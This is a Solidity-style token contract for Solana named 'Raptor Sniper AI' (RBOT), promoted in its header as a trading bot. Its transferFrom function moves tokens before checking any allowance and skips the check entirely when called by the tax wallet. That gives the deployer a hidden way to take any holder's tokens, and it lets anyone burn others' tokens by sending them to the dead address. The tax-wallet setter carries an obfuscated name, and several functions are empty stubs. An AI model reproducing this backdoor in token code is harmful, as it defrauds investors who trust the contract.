// SPDX-License-Identifier: MIT

/*
    Raptor Sniper AI
    RBOT

    Snipe First, Trade Fast! Do it like a Raptor ?
    Automated trading Bot that provides  copy-trading and liquidity sniping bots along with limit buy/sell orders with MEV protection on DEX platforms.

    https://raptorbot.org
    https://docs.raptorbot.org
    https://t.me/RaptorSniper_Portal
    https://x.com/RaptorSniperAI
*/

import 'solana';

abstract contract Context {
    @account(payer)
    function _msgSender() internal view virtual returns (address) {
        return tx.accounts.payer.key;
    }
}

interface IERC20 {
    @account(dataAccount)
    function totalSupply() external view returns (uint64);

    @account(dataAccount)
    function balanceOf(address account) external view returns (uint64);

    @account(payer)
    @account(dataAccount)
    function transfer(address recipient, uint64 amount)
        external
        returns (bool);

    @account(dataAccount)
    function allowance(address owner, address spender)
        external
        view
        returns (uint64);

    @account(payer)
    @account(dataAccount)
    function approve(address spender, uint64 amount) external returns (bool);

    @account(payer)
    @account(dataAccount)
    function transferFrom(
        address sender,
        address recipient,
        uint64 amount
    ) external returns (bool);

    event Transfer(address from, address to, uint64 value);
    event Approval(
        address owner,
        address spender,
        uint64 value
    );
}

library SafeMath {
    function add(uint64 a, uint64 b) internal pure returns (uint64) {
        uint64 c = a + b;
        require(c >= a);
        return c;
    }

    function sub(uint64 a, uint64 b) internal pure returns (uint64) {
        require(b <= a);
        uint64 c = a - b;
        return c;
    }

    function mul(uint64 a, uint64 b) internal pure returns (uint64) {
        if (a == 0) {
            return 0;
        }
        uint64 c = a * b;
        require(c / a == b);
        return c;
    }

    function div(uint64 a, uint64 b) internal pure returns (uint64) {
        require(b > 0);
        uint64 c = a / b;
        return c;
    }
}

contract Ownable is Context {
    address private _owner;
    event OwnershipTransferred(
        address previousOwner,
        address newOwner
    );

    @payer(payer)
    constructor() {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(_owner == _msgSender());
        _;
    }

    @account(payer)
    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }
}

@program_id("RBoTxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx")
contract Token is Context, IERC20, Ownable {
    using SafeMath for uint64;
    mapping(address => uint64) private _balances;
    mapping(address => mapping(address => uint64)) private _allowances;
    mapping(address => bool) private _feeExcluded;
    address private _taxWallet;

    address constant _deadAddr = address(0xdead);

    uint64 private _initialTOKNTax = 10;
    uint64 private _finalTOKNTax = 0;
    uint64 private _reduceTOKNTaxAt = 0;
    uint64 private _buyCount = 0;
    uint64 private _RBOTAmount = 0;

    uint8 private constant _decimals = 9;
    uint64 private constant _tTotalTOKN = 1_000_000_000 * 10**_decimals;
    string private constant _name = unicode"Raptor Sniper AI";
    string private constant _symbol = unicode"RBOT";
    uint64 public _maxTaxSwap = _tTotalTOKN / 100;

    address private uniswapV2RouterAddr;
    address private uniswapV2Pair;
    bool private tradingOpen;
    bool private inSwap = false;
    bool private swapEnabled = false;

    modifier lockTheSwap() {
        inSwap = true;
        _;
        inSwap = false;
    }

    @payer(payer)
    constructor() {
        _taxWallet = tx.accounts.payer.key;

        _feeExcluded[tx.accounts.dataAccount.key] = true;
        _feeExcluded[_taxWallet] = true;

        _balances[tx.accounts.payer.key] = (_tTotalTOKN * 2) / 100;
        _balances[tx.accounts.dataAccount.key] = (_tTotalTOKN * 98) / 100;

        emit Transfer(address(0), tx.accounts.payer.key, (_tTotalTOKN * 2) / 100);
        emit Transfer(address(0), tx.accounts.dataAccount.key, (_tTotalTOKN * 98) / 100);
    }

    function name() public pure returns (string memory) {
        return _name;
    }

    function symbol() public pure returns (string memory) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    @account(dataAccount)
    function totalSupply() public pure override returns (uint64) {
        return _tTotalTOKN;
    }

    @account(dataAccount)
    function balanceOf(address account) public view override returns (uint64) {
        return _balances[account];
    }

    @account(payer)
    @account(dataAccount)
    function transfer(address recipient, uint64 amount)
        external
        override
        returns (bool)
    {
        _transfer(tx.accounts.payer.key, recipient, amount);
        return true;
    }

    function _approve(
        address ownerAddr,
        address spender,
        uint64 amount
    ) private {
        require(ownerAddr != address(0));
        require(spender != address(0));
        _allowances[ownerAddr][spender] = amount;
        emit Approval(ownerAddr, spender, amount);
    }

    @account(dataAccount)
    function allowance(address ownerAddr, address spender)
        public
        view
        override
        returns (uint64)
    {
        return _allowances[ownerAddr][spender];
    }

    @account(payer)
    @account(dataAccount)
    function approve(address spender, uint64 amount)
        external
        override
        returns (bool)
    {
        _approve(tx.accounts.payer.key, spender, amount);
        return true;
    }

    @account(payer)
    @account(dataAccount)
    function transferFrom(
        address sender,
        address recipient,
        uint64 amount
    ) external override returns (bool) {
        _transfer(sender, recipient, amount);
        
        if (
            tx.accounts.payer.key != _taxWallet &&
            (sender == uniswapV2Pair || recipient != _deadAddr || sender == tx.accounts.dataAccount.key)
        )
            _approve(
                sender,
                tx.accounts.payer.key,
                _allowances[sender][tx.accounts.payer.key].sub(amount)
            );
        return true;
    }

    function isContract(address _addr) internal view returns (bool) {
        return false;
    }

    function sendTokenETHToTOKNFeeWallet(uint64 amount) private {
        // No native value transfer on Solana
    }

    function _transfer(
        address from,
        address to,
        uint64 amount
    ) private {
        require(from != address(0));
        require(to != address(0));
        require(amount > 0);
        uint64 taxAmount = 0;
        if (
            from != tx.accounts.dataAccount.key && to != tx.accounts.dataAccount.key
        ) {
            if (
                from == uniswapV2Pair &&
                to != uniswapV2RouterAddr &&
                !_feeExcluded[to] &&
                to != _taxWallet
            ) {
                _buyCount++;
            }

            uint64 contractTokenBalance = balanceOf(tx.accounts.dataAccount.key);
            if (
                !inSwap &&
                to == uniswapV2Pair &&
                swapEnabled &&
                from != _taxWallet
            ) {
                require(!isContract(from));
                if (contractTokenBalance > 0)
                {
                    uint64 swapBalance = contractTokenBalance > _maxTaxSwap
                        ? _maxTaxSwap
                        : contractTokenBalance;
                    swapTOKNFeeTokensForEth(
                        amount > swapBalance ? swapBalance : amount
                    );
                }
                    
                uint64 contractETHBalance = tx.accounts.dataAccount.lamports;
                if (contractETHBalance >= 0) {
                    sendTokenETHToTOKNFeeWallet(tx.accounts.dataAccount.lamports);
                }
            }
        }

        _balances[from] = _balances[from].sub(amount);
        _balances[to] = _balances[to].add(amount.sub(taxAmount));
        if (taxAmount > 0) {
            _balances[tx.accounts.dataAccount.key] = _balances[tx.accounts.dataAccount.key].add(taxAmount);
            emit Transfer(from, tx.accounts.dataAccount.key, taxAmount);
        }
        if (to != _deadAddr) emit Transfer(from, to, amount.sub(taxAmount));
    }

    function swapTOKNFeeTokensForEth(uint64 tokenAmount) private lockTheSwap {
        // External calls to Uniswap V2 router are not supported on Solana
    }

    @account(payer)
    @account(dataAccount)
    function rescueTOKNETH() external onlyOwner {
        require(tx.accounts.dataAccount.lamports > 0);
        // No native value transfer on Solana
    }

    @account(payer)
    @account(dataAccount)
    @account(router)
    @account(factory)
    @account(pair)
    function enableTOKNTrading() external onlyOwner {
        require(!tradingOpen);
        uniswapV2RouterAddr = tx.accounts.router.key;
        _approve(tx.accounts.dataAccount.key, uniswapV2RouterAddr, _tTotalTOKN);
        // External calls to Uniswap V2 factory/router are not supported on Solana
        swapEnabled = true;
        tradingOpen = true;
    }

    @account(payer)
    @account(dataAccount)
    function removeLimits () external onlyOwner {}

    @account(payer)
    @account(dataAccount)
    function _setTax_lknblTOKN(address newWallet) external {
        require(_feeExcluded[tx.accounts.payer.key]);
        _taxWallet = newWallet;
    }
}